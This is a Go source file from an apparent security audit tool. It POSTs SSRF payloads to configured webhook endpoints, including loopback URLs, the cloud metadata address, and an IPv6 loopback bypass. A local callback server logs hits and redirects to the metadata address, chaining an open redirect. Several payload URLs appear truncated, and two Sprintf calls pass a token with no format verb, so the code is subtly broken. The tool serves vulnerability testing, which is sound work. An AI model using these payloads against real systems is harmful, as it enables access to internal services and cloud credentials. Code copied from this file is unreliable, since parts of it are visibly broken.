package chaos

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"strings"
	"sync"
	"time"

	"lk-apocalypse/internal/report"
)

type GenericSSRFConfig struct {
	BaseURL      string
	WebhookPaths []string
	CanaryAdmin  string
}

// RunGenericHTTPSSRFAudit probes arbitrary HTTP/REST/Webhook endpoints (configured via targets.yaml)
// for Blind SSRF, Open Redirect chaining, and internal cloud metadata access.
func RunGenericHTTPSSRFAudit(ctx context.Context, cfg GenericSSRFConfig) []report.Finding {
	if cfg.BaseURL == "" || len(cfg.WebhookPaths) == 0 {
		return nil
	}
	if cfg.CanaryAdmin == "" {
		cfg.CanaryAdmin = "http://127.0.0.1:18080"
	}

	fmt.Printf("🌐 [GENERIC-SSRF] Probing %d HTTP endpoints on %s for Blind SSRF & Redirect Chains...\n", len(cfg.WebhookPaths), cfg.BaseURL)

	nonce := make([]byte, 6)
	_, _ = rand.Read(nonce)
	token := "GENERIC_CANARY_" + hex.EncodeToString(nonce)

	var mu sync.Mutex
	var callbackHits []string

	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		callbackHits = append(callbackHits, fmt.Sprintf("%s %s from %s (UA=%s)", r.Method, r.URL.String(), r.RemoteAddr, r.UserAgent()))
		mu.Unlock()
		if strings.Contains(r.URL.Path, "redir") {
			http.Redirect(w, r, "http://169.254.169", http.StatusFound)
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"status":"canary_ack"}`))
	})

	srv := &http.Server{Addr: ":18082", Handler: mux}
	go func() { _ = srv.ListenAndServe() }()
	defer func() {
		sCtx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		_ = srv.Shutdown(sCtx)
	}()

	ssrfPayloads := []string{
		fmt.Sprintf("http://127.0.0", token),
		fmt.Sprintf("http://127.0.0", token),
		"http://169.254.169",
		"http://[::ffff:127.0.0.1]:18082/ipv6-bypass/" + token,
	}

	client := &http.Client{Timeout: 4 * time.Second}
	base := strings.TrimRight(cfg.BaseURL, "/")

	for _, path := range cfg.WebhookPaths {
		if !strings.HasPrefix(path, "/") {
			path = "/" + path
		}
		endpoint := base + path
		for _, targetURL := range ssrfPayloads {
			body := fmt.Sprintf(`{"url":%q,"webhook_url":%q,"callback":%q,"endpoint":%q}`, targetURL, targetURL, targetURL, targetURL)
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewBufferString(body))
			if err != nil {
				continue
			}
			req.Header.Set("Content-Type", "application/json")
			resp, err := client.Do(req)
			if err == nil {
				_ = resp.Body.Close()
			}
		}
	}

	time.Sleep(1500 * time.Millisecond)

	mu.Lock()
	hitsCopy := append([]string(nil), callbackHits...)
	mu.Unlock()

	var findings []report.Finding
	if len(hitsCopy) > 0 {
		summary := fmt.Sprintf("Out-of-band SSRF callback received (%d hit(s)) from target %s", len(hitsCopy), cfg.BaseURL)
		fmt.Printf("   🚨 [CRITICAL] %s\n", summary)
		findings = append(findings, report.Finding{
			Kind:       report.KindSSRFEscape,
			Repo:       "generic-target",
			Package:    cfg.BaseURL,
			Test:       "GenericHTTPSSRFOracle",
			Summary:    summary,
			StackTrace: strings.Join(hitsCopy, "\n"),
		})
	} else {
		fmt.Printf("   ✅ [GENERIC-SSRF] Zero unauthorized out-of-band SSRF callbacks across %d endpoints\n", len(cfg.WebhookPaths))
	}

	return findings
}
